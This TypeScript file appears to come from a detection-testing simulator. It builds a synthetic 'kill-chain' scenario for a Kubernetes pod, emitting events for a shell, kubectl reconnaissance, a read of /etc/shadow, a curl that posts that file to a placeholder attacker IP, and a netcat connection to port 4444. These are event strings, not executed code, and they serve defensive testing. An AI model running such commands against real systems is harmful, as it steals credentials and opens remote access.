// kill-chain: one pod walks through four attack stages in order.
// A shell started by the container's main shell (pid 1) runs two recon commands
// against the Kubernetes API, reads a credential file, then makes two outbound
// connections to a public address. Tree: [sh] 1 -> bash 214 -> kubectl/cat/curl/nc.
import { accepted, makeContainer, type Container } from '../events.js';
import { FIELDS, RULES } from '../rules.js';
import type { Scenario, ScenarioContext, SimItem } from '../scenario.js';
import { ATTACKER_IP, event, outbound, proc, type Step } from './lineage.js';

export function killChainSteps(c: Container, ns: string, spread: number): Step[] {
  const t = (i: number) => i * spread;
  return [
    { at: t(0), rule: RULES.shell, proc: proc('bash', 'bash', 214, 1, 'sh') },
    { at: t(1), rule: RULES.k8sApi, proc: proc('kubectl', `kubectl get pods -n ${ns}`, 217, 214, 'bash') },
    { at: t(2), rule: RULES.k8sApi, proc: proc('kubectl', 'kubectl auth can-i --list', 218, 214, 'bash') },
    {
      at: t(3), rule: RULES.sensitiveRead, proc: proc('cat', 'cat /etc/shadow', 220, 214, 'bash'),
      fields: { [FIELDS.fdName]: '/etc/shadow' },
    },
    {
      at: t(4), rule: RULES.outbound,
      proc: proc('curl', `curl -s -X POST --data-binary @/etc/shadow http://${ATTACKER_IP}/x`, 221, 214, 'bash'),
      fields: outbound(c, ATTACKER_IP, 80, 41_221),
    },
    {
      at: t(5), rule: RULES.outbound, proc: proc('nc', `nc ${ATTACKER_IP} 4444`, 222, 214, 'bash'),
      fields: outbound(c, ATTACKER_IP, 4444, 41_222),
    },
  ];
}

export function killChainItems(ctx: ScenarioContext, c: Container, shiftMs = 0): SimItem[] {
  const ns = c.namespace ?? ctx.namespace;
  return killChainSteps(c, ns, ctx.spreadMs).map((s) => {
    const step = { ...s, at: s.at + shiftMs };
    return accepted(step.at, event(ctx, c, step));
  });
}

export const killChain: Scenario = {
  name: 'kill-chain',
  description: 'Shell, recon, credential read, two outbound connections: 4 stages on one pod (6 events, --spread apart)',
  defaultRate: 10,
  build(ctx) {
    return killChainItems(ctx, makeContainer(ctx.rng, ctx.target));
  },
};
